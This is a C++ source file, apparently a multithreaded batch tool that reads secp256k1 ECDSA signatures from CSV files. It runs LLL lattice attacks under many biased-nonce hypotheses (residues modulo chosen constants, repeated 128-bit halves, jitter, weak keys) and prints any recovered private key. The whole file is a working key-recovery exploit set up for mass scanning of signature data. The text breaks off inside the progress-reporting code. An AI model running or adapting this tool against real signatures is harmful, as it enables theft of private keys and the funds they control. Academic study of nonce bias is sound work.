#include <gmp.h>
#include <gmpxx.h>

#include <algorithm>
#include <atomic>
#include <cctype>
#include <chrono>
#include <cmath>
#include <cstdint>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <mutex>
#include <sstream>
#include <string>
#include <thread>
#include <vector>

namespace fs = std::filesystem;

static double now_sec() {
    using clock = std::chrono::steady_clock;
    return std::chrono::duration<double>(clock::now().time_since_epoch()).count();
}

// ============================================================================
// secp256k1 константы и арифметика проверки d_cand
// ============================================================================
struct SecpConsts {
    mpz_class P, N, Gx, Gy;
    SecpConsts()
        : P("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F", 16),
          N("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141", 16),
          Gx("79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798", 16),
          Gy("483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8", 16) {}
};

static const SecpConsts SECP;

struct ECPoint {
    mpz_class x, y;
    bool inf = true;
};

static ECPoint ec_add(const ECPoint& A, const ECPoint& B) {
    if (A.inf) return B;
    if (B.inf) return A;
    if (A.x == B.x) {
        if ((A.y + B.y) % SECP.P == 0) return {0, 0, true};
        mpz_class num = (3 * A.x * A.x) % SECP.P;
        mpz_class den = (2 * A.y) % SECP.P;
        mpz_class inv;
        mpz_invert(inv.get_mpz_t(), den.get_mpz_t(), SECP.P.get_mpz_t());
        mpz_class lam = (num * inv) % SECP.P;
        mpz_class x3 = (lam * lam - 2 * A.x) % SECP.P;
        if (x3 < 0) x3 += SECP.P;
        mpz_class y3 = (lam * (A.x - x3) - A.y) % SECP.P;
        if (y3 < 0) y3 += SECP.P;
        return {x3, y3, false};
    }
    mpz_class dx = (B.x - A.x) % SECP.P;
    if (dx < 0) dx += SECP.P;
    mpz_class dy = (B.y - A.y) % SECP.P;
    if (dy < 0) dy += SECP.P;
    mpz_class inv;
    mpz_invert(inv.get_mpz_t(), dx.get_mpz_t(), SECP.P.get_mpz_t());
    mpz_class lam = (dy * inv) % SECP.P;
    mpz_class x3 = (lam * lam - A.x - B.x) % SECP.P;
    if (x3 < 0) x3 += SECP.P;
    mpz_class y3 = (lam * (A.x - x3) - A.y) % SECP.P;
    if (y3 < 0) y3 += SECP.P;
    return {x3, y3, false};
}

static ECPoint ec_mul_G(mpz_class k) {
    k %= SECP.N;
    if (k < 0) k += SECP.N;
    ECPoint res{0, 0, true};
    ECPoint base{SECP.Gx, SECP.Gy, false};
    while (k > 0) {
        if (mpz_tstbit(k.get_mpz_t(), 0)) res = ec_add(res, base);
        base = ec_add(base, base);
        k >>= 1;
    }
    return res;
}

struct Sig {
    mpz_class r, s, z, t, u;
};

static bool verify_d(mpz_class d_cand, const std::vector<Sig>& window) {
    d_cand %= SECP.N;
    if (d_cand < 0) d_cand += SECP.N;
    if (d_cand == 0) return false;
    // Быстрая проверка первой подписи: R_x mod N == r0
    for (size_t i = 0; i < std::min<size_t>(2, window.size()); ++i) {
        mpz_class k_i = (window[i].t * d_cand + window[i].u) % SECP.N;
        if (k_i == 0) return false;
        ECPoint R = ec_mul_G(k_i);
        if (R.inf || (R.x % SECP.N) != window[i].r) return false;
    }
    return true;
}

// ============================================================================
// Быстрая точная LLL-редукция на mpz_class + 1024-бит mpf_class Gram-Schmidt
// ============================================================================
static void lll_reduce_gmp(std::vector<std::vector<mpz_class>>& B) {
    const int n = static_cast<int>(B.size());
    const int m = static_cast<int>(B[0].size());

    std::vector<std::vector<mpf_class>> Bf(n, std::vector<mpf_class>(m));
    std::vector<std::vector<mpf_class>> ortho(n, std::vector<mpf_class>(m));
    std::vector<std::vector<mpf_class>> mu(n, std::vector<mpf_class>(n));
    std::vector<mpf_class> norm_sq(n);
    const mpf_class delta(0.99);
    const mpf_class half(0.5);

    auto sync_row_f = [&](int i) {
        for (int c = 0; c < m; ++c) Bf[i][c] = mpf_class(B[i][c]);
    };
    for (int i = 0; i < n; ++i) sync_row_f(i);

    int gs_valid = 0;
    auto compute_gs_row = [&](int i) {
        for (int c = 0; c < m; ++c) ortho[i][c] = Bf[i][c];
        for (int j = 0; j < i; ++j) {
            if (norm_sq[j] == 0) {
                mu[i][j] = 0;
            } else {
                mpf_class dot(0);
                for (int c = 0; c < m; ++c) dot += Bf[i][c] * ortho[j][c];
                mu[i][j] = dot / norm_sq[j];
                for (int c = 0; c < m; ++c) ortho[i][c] -= mu[i][j] * ortho[j][c];
            }
        }
        mpf_class ns(0);
        for (int c = 0; c < m; ++c) ns += ortho[i][c] * ortho[i][c];
        norm_sq[i] = ns;
    };
    auto ensure_gs = [&](int up_to) {
        while (gs_valid <= up_to) {
            compute_gs_row(gs_valid);
            ++gs_valid;
        }
    };

    int k = 1;
    while (k < n) {
        ensure_gs(k);
        bool changed = false;
        for (int j = k - 1; j >= 0; --j) {
            if (abs(mu[k][j]) > half) {
                mpf_class rounded = floor(mu[k][j] + half);
                mpz_class q(rounded);
                if (q != 0) {
                    for (int c = 0; c < m; ++c) B[k][c] -= q * B[j][c];
                    mpf_class qf(q);
                    mu[k][j] -= qf;
                    for (int l = 0; l < j; ++l) mu[k][l] -= qf * mu[j][l];
                    changed = true;
                }
            }
        }
        if (changed) {
            sync_row_f(k);
            compute_gs_row(k);
        }
        mpf_class lhs = norm_sq[k];
        mpf_class rhs = (delta - mu[k][k - 1] * mu[k][k - 1]) * norm_sq[k - 1];
        if (lhs >= rhs) {
            ++k;
        } else {
            B[k].swap(B[k - 1]);
            Bf[k].swap(Bf[k - 1]);
            gs_valid = std::min(gs_valid, k - 1);
            k = std::max(1, k - 1);
        }
    }
}

struct ModuleSpec {
    std::string name;
    mpz_class C;
    mpz_class invC;
    int min_diff;
    int min_direct;
    int min_lows;
};

static bool solve_ab_lattice(
    const std::vector<mpz_class>& A,
    const std::vector<mpz_class>& B_vec,
    const mpz_class& scale_S,
    const std::vector<Sig>& win,
    mpz_class& out_d,
    const mpz_class& weight_d = mpz_class(1)
) {
    const int dim = static_cast<int>(A.size());
    if (dim < 2) return false;

    const int n_mat = dim + 2;
    std::vector<std::vector<mpz_class>> M(n_mat, std::vector<mpz_class>(n_mat, mpz_class(0)));
    mpz_class NS = SECP.N * scale_S;
    for (int i = 0; i < dim; ++i) {
        M[i][i] = NS;
        M[dim][i] = A[i] * scale_S;
        M[dim + 1][i] = B_vec[i] * scale_S;
    }
    M[dim][dim] = weight_d;
    M[dim + 1][dim + 1] = SECP.N;

    lll_reduce_gmp(M);

    for (int r = 0; r < n_mat; ++r) {
        if (weight_d > 1 && (M[r][dim] % weight_d != 0)) continue;
        mpz_class cand = abs(M[r][dim] / weight_d) % SECP.N;
        if (cand == 0) continue;
        if (abs(M[r][dim + 1]) != SECP.N && abs(M[r][dim + 1]) != 0) continue;
        if (verify_d(cand, win)) {
            out_d = cand;
            return true;
        }
        mpz_class neg_cand = (SECP.N - cand) % SECP.N;
        if (verify_d(neg_cand, win)) {
            out_d = neg_cand;
            return true;
        }
    }
    return false;
}

static bool solve_diff_c(const std::vector<Sig>& win, const ModuleSpec& mod, mpz_class& out_d) {
    const int dim = static_cast<int>(win.size()) - 1;
    if (dim < 2) return false;

    std::vector<mpz_class> A(dim), B_vec(dim);
    for (int i = 0; i < dim; ++i) {
        A[i] = ((win[i + 1].t - win[0].t) * mod.invC) % SECP.N;
        if (A[i] < 0) A[i] += SECP.N;
        B_vec[i] = ((win[i + 1].u - win[0].u) * mod.invC) % SECP.N;
        if (B_vec[i] < 0) B_vec[i] += SECP.N;
    }
    return solve_ab_lattice(A, B_vec, mod.C, win, out_d);
}

static bool solve_direct_c(const std::vector<Sig>& win, const ModuleSpec& mod, const mpz_class& known_rem, mpz_class& out_d) {
    const int dim = static_cast<int>(win.size());
    if (dim < 2) return false;

    // Центрированный прямой режим: q_i = (k_i - r_known)/C, q'_i = q_i - floor(N / (2*C)), |q'_i| <= N / (2*C)
    mpz_class twoC = 2 * mod.C;
    mpz_class center = SECP.N / twoC;
    mpz_class rem_mod = known_rem % mod.C;
    if (rem_mod < 0) rem_mod += mod.C;

    std::vector<mpz_class> A(dim), B_vec(dim);
    for (int i = 0; i < dim; ++i) {
        A[i] = (win[i].t * mod.invC) % SECP.N;
        if (A[i] < 0) A[i] += SECP.N;
        B_vec[i] = ((win[i].u - rem_mod) * mod.invC - center) % SECP.N;
        if (B_vec[i] < 0) B_vec[i] += SECP.N;
    }
    return solve_ab_lattice(A, B_vec, twoC, win, out_d);
}

static bool solve_lows_c(const std::vector<Sig>& win, const ModuleSpec& mod, mpz_class& out_d) {
    // H141: смешанный BIP-62 LOW_S (±q_i * C) — центрирование около 0 с scale_S = C.
    const int dim = static_cast<int>(win.size());
    if (dim < 3) return false;

    std::vector<mpz_class> A(dim), B_vec(dim);
    for (int i = 0; i < dim; ++i) {
        A[i] = (win[i].t * mod.invC) % SECP.N;
        if (A[i] < 0) A[i] += SECP.N;
        B_vec[i] = (win[i].u * mod.invC) % SECP.N;
        if (B_vec[i] < 0) B_vec[i] += SECP.N;
    }
    return solve_ab_lattice(A, B_vec, mod.C, win, out_d);
}

static bool solve_h103_128b(const std::vector<Sig>& win, const ModuleSpec& mod, mpz_class& out_d) {
    // H103: повтор 128b половины k_i = w_i * (1 + 2^128) mod N при C | w_i (4x4 LLL за 2 подписи).
    if (win.size() < 2) return false;
    mpz_class m128 = (mpz_class(1) << 128) + 1;
    mpz_class C_eff = (mod.C * m128) % SECP.N;
    mpz_class inv_eff;
    if (mpz_invert(inv_eff.get_mpz_t(), C_eff.get_mpz_t(), SECP.N.get_mpz_t()) == 0) return false;

    mpz_class q_bound = (mpz_class(1) << 128) / mod.C;
    if (q_bound < 1) q_bound = 1;
    mpz_class W = SECP.N / q_bound;
    if (W < 1) W = 1;
    mpz_class half_q = q_bound / 2;

    const int dim = 2;
    std::vector<mpz_class> A(dim), B_vec(dim);
    for (int i = 0; i < dim; ++i) {
        A[i] = (win[i].t * inv_eff) % SECP.N;
        if (A[i] < 0) A[i] += SECP.N;
        B_vec[i] = (win[i].u * inv_eff - half_q) % SECP.N;
        if (B_vec[i] < 0) B_vec[i] += SECP.N;
    }
    std::vector<Sig> win2(win.begin(), win.begin() + 2);
    return solve_ab_lattice(A, B_vec, W, win2, out_d);
}

static bool solve_diff_pairs_c(const std::vector<Sig>& win, const ModuleSpec& mod, mpz_class& out_d) {
    // H45: разностно-делимые независимые пары C | (k_{2j+1} - k_{2j}) при случайных 256b nonce.
    const int num_pairs = static_cast<int>(win.size()) / 2;
    if (num_pairs < 2) return false;
    std::vector<mpz_class> A(num_pairs), B_vec(num_pairs);
    for (int j = 0; j < num_pairs; ++j) {
        A[j] = ((win[2 * j + 1].t - win[2 * j].t) * mod.invC) % SECP.N;
        if (A[j] < 0) A[j] += SECP.N;
        B_vec[j] = ((win[2 * j + 1].u - win[2 * j].u) * mod.invC) % SECP.N;
        if (B_vec[j] < 0) B_vec[j] += SECP.N;
    }
    return solve_ab_lattice(A, B_vec, mod.C, win, out_d);
}

static bool solve_jitter_c(const std::vector<Sig>& win, const ModuleSpec& mod, mpz_class& out_d) {
    // H135: джиттер остатка k_i mod C ∈ {-1, 0, +1} при большом C (>= 100 бит).
    if (win.size() < 2 || mpz_sizeinbase(mod.C.get_mpz_t(), 2) < 100) return false;
    mpz_class twoC = 2 * mod.C;
    mpz_class center = SECP.N / twoC;
    std::vector<Sig> win2(win.begin(), win.begin() + 2);
    std::vector<mpz_class> A(2), B_vec(2);
    A[0] = (win2[0].t * mod.invC) % SECP.N;
    if (A[0] < 0) A[0] += SECP.N;
    A[1] = (win2[1].t * mod.invC) % SECP.N;
    if (A[1] < 0) A[1] += SECP.N;

    const int eps_vals[3] = {0, 1, -1};
    for (int e0 : eps_vals) {
        for (int e1 : eps_vals) {
            if (e0 == 0 && e1 == 0) continue;
            B_vec[0] = ((win2[0].u - e0) * mod.invC - center) % SECP.N;
            if (B_vec[0] < 0) B_vec[0] += SECP.N;
            B_vec[1] = ((win2[1].u - e1) * mod.invC - center) % SECP.N;
            if (B_vec[1] < 0) B_vec[1] += SECP.N;
            if (solve_ab_lattice(A, B_vec, twoC, win2, out_d)) return true;
        }
    }
    return false;
}

static bool solve_weak_d_c(
    const std::vector<Sig>& win,
    const ModuleSpec& mod,
    const mpz_class& known_rem,
    int d_bits,
    mpz_class& out_d
) {
    // H108: слабый ключ |d| < 2^d_bits — вес M[dim][dim] = N >> d_bits сокращает требуемое число подписей вдвое.
    const int dim = static_cast<int>(win.size());
    if (dim < 2 || d_bits <= 0 || d_bits >= 256) return false;
    mpz_class twoC = 2 * mod.C;
    mpz_class center = SECP.N / twoC;
    mpz_class rem_mod = known_rem % mod.C;
    if (rem_mod < 0) rem_mod += mod.C;
    mpz_class w_d = SECP.N >> d_bits;
    if (w_d < 1) w_d = 1;

    std::vector<mpz_class> A(dim), B_vec(dim);
    for (int i = 0; i < dim; ++i) {
        A[i] = (win[i].t * mod.invC) % SECP.N;
        if (A[i] < 0) A[i] += SECP.N;
        B_vec[i] = ((win[i].u - rem_mod) * mod.invC - center) % SECP.N;
        if (B_vec[i] < 0) B_vec[i] += SECP.N;
    }
    return solve_ab_lattice(A, B_vec, twoC, win, out_d, w_d);
}

static mpz_class centered_mod(mpz_class x, const mpz_class& mod) {
    x %= mod;
    if (x < 0) x += mod;
    if (x > mod / 2) x -= mod;
    return x;
}

static bool solve_blind_c(
    const std::vector<Sig>& win,
    const ModuleSpec& mod,
    const mpz_class& known_rem,
    double& out_min_bits,
    mpz_class& out_d
) {
    // H149: слепой детектор утечки (k_i ≡ r mod C) без знания d через норму строк с rw[m+1] != 0.
    const int m = static_cast<int>(win.size());
    if (m < 3) { out_min_bits = 999.0; return false; }

    mpz_class rem_mod = known_rem % mod.C;
    if (rem_mod < 0) rem_mod += mod.C;
    mpz_class half_q = (SECP.N / mod.C) / 2;
    const int n_mat = m + 2;
    std::vector<std::vector<mpz_class>> M(n_mat, std::vector<mpz_class>(n_mat, mpz_class(0)));
    mpz_class NC = SECP.N * mod.C;
    for (int i = 0; i < m; ++i) {
        M[i][i] = NC;
        mpz_class ti = (win[i].t * mod.invC) % SECP.N;
        if (ti < 0) ti += SECP.N;
        M[m][i] = ti * mod.C;
        mpz_class bi = centered_mod((win[i].u - rem_mod) * mod.invC - half_q, SECP.N);
        M[m + 1][i] = bi * mod.C;
    }
    M[m][m] = 1;
    M[m + 1][m + 1] = SECP.N;

    lll_reduce_gmp(M);

    bool have_target = false;
    mpz_class min_ns = 0;
    for (int r = 0; r < n_mat; ++r) {
        if (M[r][m + 1] == 0) continue;
        mpz_class ns = 0;
        for (int c = 0; c < n_mat; ++c) ns += M[r][c] * M[r][c];
        if (!have_target || ns < min_ns) {
            min_ns = ns;
            have_target = true;
        }
        mpz_class cand = abs(M[r][m]) % SECP.N;
        if (cand != 0) {
            if (verify_d(cand, win)) { out_d = cand; return true; }
            mpz_class neg_c = (SECP.N - cand) % SECP.N;
            if (verify_d(neg_c, win)) { out_d = neg_c; return true; }
        }
    }
    if (!have_target || min_ns <= 0) {
        out_min_bits = 999.0;
        return false;
    }
    signed long int exp2 = 0;
    double mant = mpz_get_d_2exp(&exp2, min_ns.get_mpz_t());
    out_min_bits = 0.5 * (std::log2(mant) + static_cast<double>(exp2));
    return false;
}

static bool parse_hex_field(std::string s, mpz_class& out) {
    auto not_space = [](unsigned char ch) { return !std::isspace(ch); };
    s.erase(s.begin(), std::find_if(s.begin(), s.end(), not_space));
    s.erase(std::find_if(s.rbegin(), s.rend(), not_space).base(), s.end());
    if (s.size() >= 2 && s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s = s.substr(2);
    return !s.empty() && out.set_str(s, 16) == 0;
}

static std::vector<Sig> load_csv_window_pool(const std::string& path, size_t max_read) {
    std::vector<Sig> out;
    std::ifstream in(path);
    if (!in) return out;
    std::string line;
    mpz_class inv_s;
    while (out.size() < max_read && std::getline(in, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (line.empty() || line[0] == '#') continue;
        std::stringstream ss(line);
        std::string r_s, s_s, z_s;
        if (!std::getline(ss, r_s, ',')) continue;
        if (!std::getline(ss, s_s, ',')) continue;
        if (!std::getline(ss, z_s, ',')) continue;
        if (r_s == "r" || r_s == "R") continue;
        Sig sg;
        if (!parse_hex_field(r_s, sg.r)) continue;
        if (!parse_hex_field(s_s, sg.s)) continue;
        if (!parse_hex_field(z_s, sg.z)) continue;
        sg.r %= SECP.N;
        sg.s %= SECP.N;
        sg.z %= SECP.N;
        if (sg.r <= 0 || sg.s <= 0) continue;
        if (mpz_invert(inv_s.get_mpz_t(), sg.s.get_mpz_t(), SECP.N.get_mpz_t()) == 0) continue;
        sg.t = (sg.r * inv_s) % SECP.N;
        sg.u = (sg.z * inv_s) % SECP.N;
        out.push_back(std::move(sg));
    }
    return out;
}

int main(int argc, char** argv) {
    mpf_set_default_prec(1024);

    std::string filelist_path;
    std::string modules_arg = "5n-21_smooth,5n+7_smooth,n+2_smooth,6n+1_smooth,n+1_smooth";
    std::string mode = "both"; // "diff", "direct", "both"
    mpz_class known_rem(0);
    int threads = static_cast<int>(std::thread::hardware_concurrency());
    if (threads <= 0) threads = 8;
    int windows_per_file = 3;
    int stride = 1;
    int win_size_override = 0;
    int d_bits = 0;
    size_t max_read = 64;

    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto need = [&]() -> std::string {
            if (i + 1 >= argc) { std::cerr << "Missing arg for " << a << "\n"; std::exit(2); }
            return argv[++i];
        };
        if (a == "--filelist") filelist_path = need();
        else if (a == "--modules") modules_arg = need();
        else if (a == "--mode") mode = need();
        else if (a == "--known-rem") known_rem.set_str(need(), 0);
        else if (a == "--threads") threads = std::stoi(need());
        else if (a == "--windows") windows_per_file = std::stoi(need());
        else if (a == "--stride") stride = std::stoi(need());
        else if (a == "--win-size") win_size_override = std::stoi(need());
        else if (a == "--d-bits") d_bits = std::stoi(need());
        else if (a == "--max-read") max_read = std::stoull(need());
    }

    if (filelist_path.empty()) {
        std::cerr << "Usage: c_diff_lll_engine --filelist <paths.txt> [--mode diff|direct|both|lows|h103|diff_pairs|jitter|weak_d|all|blind] [--known-rem r] [--d-bits B] [--modules ...] [--windows N] [--threads T]\n";
        return 2;
    }

    auto mk_mod = [&](const std::string& name, const std::string& dec, int m_diff, int m_dir) -> ModuleSpec {
        ModuleSpec ms;
        ms.name = name;
        ms.C.set_str(dec, 10);
        mpz_invert(ms.invC.get_mpz_t(), ms.C.get_mpz_t(), SECP.N.get_mpz_t());
        ms.min_diff = m_diff;
        ms.min_direct = m_dir;
        ms.min_lows = std::max(3, m_dir + 1);
        return ms;
    };

    std::vector<ModuleSpec> all_known = {
        mk_mod("5n-21_smooth", "80473645339637553643310014226137759787250032", 3, 2),
        mk_mod("5n+7_smooth", "982421564893473312300341167427271262812", 4, 3),
        mk_mod("n+2_smooth", "747399703096240212033", 5, 4),
        mk_mod("n-1_p6", "174723607534414371449", 5, 4),
        mk_mod("n-1_p5", "107361793816595537", 6, 5),
        mk_mod("6n+1_smooth", "25804389067054487", 6, 5),
        mk_mod("n+1_smooth", "50340689170382", 7, 6),
        mk_mod("n+1_odd", "25170344585191", 7, 6),
        mk_mod("n-1_smooth", "18051648", 12, 11),
        mk_mod("n+1_509879", "509879", 17, 15),
        mk_mod("n+1_45751", "45751", 21, 19),
        mk_mod("n-1_631", "631", 42, 36),
        mk_mod("n-1_192", "192", 74, 50),
        mk_mod("n-1_149", "149", 88, 55),
    };

    std::vector<ModuleSpec> active_mods;
    std::stringstream mss(modules_arg);
    std::string tok;
    while (std::getline(mss, tok, ',')) {
        if (tok.empty()) continue;
        bool matched = false;
        for (const auto& m : all_known) {
            if (m.name == tok) { active_mods.push_back(m); matched = true; break; }
        }
        if (!matched) {
            mpz_class customC(tok, 10);
            double log2_c = (customC > 1) ? std::log2(customC.get_d()) : 1.0;
            int bits = static_cast<int>(mpz_sizeinbase(customC.get_mpz_t(), 2));
            int m_dir = std::max(2, static_cast<int>(std::ceil(266.0 / std::max(0.5, log2_c + 1.0))));
            int m_diff = std::max(3, static_cast<int>(std::ceil(266.0 / std::max(0.5, log2_c))) + 1);
            active_mods.push_back(mk_mod("custom_" + std::to_string(bits) + "b", customC.get_str(), m_diff, m_dir));
        }
    }

    std::vector<std::string> files;
    {
        std::ifstream fl(filelist_path);
        std::string line;
        while (std::getline(fl, line)) {
            if (!line.empty() && line.back() == '\r') line.pop_back();
            if (!line.empty()) files.push_back(line);
        }
    }

    const bool do_diff = (mode == "diff" || mode == "both" || mode == "all");
    const bool do_direct = (mode == "direct" || mode == "both" || mode == "all");
    const bool do_lows = (mode == "lows" || mode == "all");
    const bool do_h103 = (mode == "h103" || mode == "all");
    const bool do_diff_pairs = (mode == "diff_pairs" || mode == "all");
    const bool do_jitter = (mode == "jitter" || mode == "all");
    const bool do_weak_d = (mode == "weak_d" || (d_bits > 0 && mode == "all"));
    const bool do_blind = (mode == "blind");
    const int eff_d_bits = (d_bits > 0 && d_bits < 256) ? d_bits : 128;

    std::cout << "[c_diff_lll_engine] mode=" << mode << " files=" << files.size()
              << " modules=" << active_mods.size() << " windows/file=" << windows_per_file
              << " stride=" << stride << " threads=" << threads << "\n" << std::flush;

    double t0 = now_sec();
    std::atomic<size_t> next_idx{0};
    std::atomic<size_t> files_done{0};
    std::atomic<size_t> lll_runs{0};
    std::atomic<size_t> hits{0};
    std::atomic<size_t> blind_anomalies{0};
    double global_min_blind_bits = 999.0;
    std::mutex io_mtx;

    std::vector<std::thread> pool;
    for (int tid = 0; tid < threads; ++tid) {
        pool.emplace_back([&]() {
            mpz_class d_found;
            std::vector<Sig> win;
            double local_min_bits = 999.0;
            while (true) {
                size_t idx = next_idx.fetch_add(1, std::memory_order_relaxed);
                if (idx >= files.size()) break;
                const std::string& fpath = files[idx];
                auto sigs = load_csv_window_pool(fpath, max_read);
                if (sigs.size() >= 2) {
                    for (const auto& mod : active_mods) {
                        const int eff_dir = (win_size_override > 1) ? win_size_override : mod.min_direct;
                        const int eff_diff = (win_size_override > 2) ? win_size_override : mod.min_diff;
                        const int eff_lows = (win_size_override > 2) ? win_size_override : mod.min_lows;
                        const int eff_blind = (win_size_override > 2) ? win_size_override : std::max(3, mod.min_direct + 1);
                        bool solved_mod = false;
                        if (do_blind && static_cast<int>(sigs.size()) >= eff_blind) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + static_cast<size_t>(eff_blind) > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + eff_blind);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                double mb = 999.0;
                                if (solve_blind_c(win, mod, known_rem, mb, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=blind file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                                if (mb < local_min_bits) local_min_bits = mb;
                                if (mb < 258.0) {
                                    blind_anomalies.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "BLIND_ANOMALY file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " min_bits=" << mb << "\n" << std::flush;
                                }
                            }
                        }
                        if (do_h103 && sigs.size() >= 2 && mpz_sizeinbase(mod.C.get_mpz_t(), 2) >= 40) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + 2 > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + 2);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_h103_128b(win, mod, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=h103 file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_direct && static_cast<int>(sigs.size()) >= eff_dir) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + static_cast<size_t>(eff_dir) > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + eff_dir);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_direct_c(win, mod, known_rem, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=direct file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_lows && static_cast<int>(sigs.size()) >= eff_lows) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + static_cast<size_t>(eff_lows) > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + eff_lows);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_lows_c(win, mod, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=lows file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_diff && static_cast<int>(sigs.size()) >= eff_diff && sigs.size() >= 3) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + static_cast<size_t>(eff_diff) > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + eff_diff);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_diff_c(win, mod, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=diff file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_diff_pairs && static_cast<int>(sigs.size()) >= 2 * eff_diff) {
                            const int pair_sigs = 2 * eff_diff;
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + static_cast<size_t>(pair_sigs) > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + pair_sigs);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_diff_pairs_c(win, mod, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=diff_pairs file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_jitter && sigs.size() >= 2 && mpz_sizeinbase(mod.C.get_mpz_t(), 2) >= 100) {
                            for (int w = 0; w < windows_per_file; ++w) {
                                size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                if (start + 2 > sigs.size()) break;
                                win.assign(sigs.begin() + start, sigs.begin() + start + 2);
                                lll_runs.fetch_add(1, std::memory_order_relaxed);
                                if (solve_jitter_c(win, mod, d_found)) {
                                    hits.fetch_add(1, std::memory_order_relaxed);
                                    std::lock_guard<std::mutex> lk(io_mtx);
                                    std::cout << "SOLVED mode=jitter file=" << fpath << " module=" << mod.name
                                              << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                              << "\n" << std::flush;
                                    solved_mod = true;
                                    break;
                                }
                            }
                        }
                        if (!solved_mod && do_weak_d) {
                            const double c_bits_w = std::max(1.0, std::log2(mod.C.get_d()) + 1.0);
                            const int eff_weak = (win_size_override > 1)
                                ? win_size_override
                                : std::max(2, static_cast<int>(std::ceil(static_cast<double>(eff_d_bits + 10) / c_bits_w)));
                            if (static_cast<int>(sigs.size()) >= eff_weak) {
                                for (int w = 0; w < windows_per_file; ++w) {
                                    size_t start = static_cast<size_t>(w) * static_cast<size_t>(stride);
                                    if (start + static_cast<size_t>(eff_weak) > sigs.size()) break;
                                    win.assign(sigs.begin() + start, sigs.begin() + start + eff_weak);
                                    lll_runs.fetch_add(1, std::memory_order_relaxed);
                                    if (solve_weak_d_c(win, mod, known_rem, eff_d_bits, d_found)) {
                                        hits.fetch_add(1, std::memory_order_relaxed);
                                        std::lock_guard<std::mutex> lk(io_mtx);
                                        std::cout << "SOLVED mode=weak_d file=" << fpath << " module=" << mod.name
                                                  << " window_start=" << start << " d=0x" << d_found.get_str(16)
                                                  << "\n" << std::flush;
                                        break;
                                    }
                                }
                            }
                        }
                    }
                }
                size_t done = files_done.fetch_add(1, std::memory_order_relaxed) + 1;
                if (done % 500 == 0 || done == files.size()) {
                    std::lock_guard<std::mutex> lk(io_mtx);
                    std::cout << "[progress] " << done << "/" << files.size()
                              << " files | lll_runs=" << lll_runs.load()
                              << " | hits=" << hits.load()
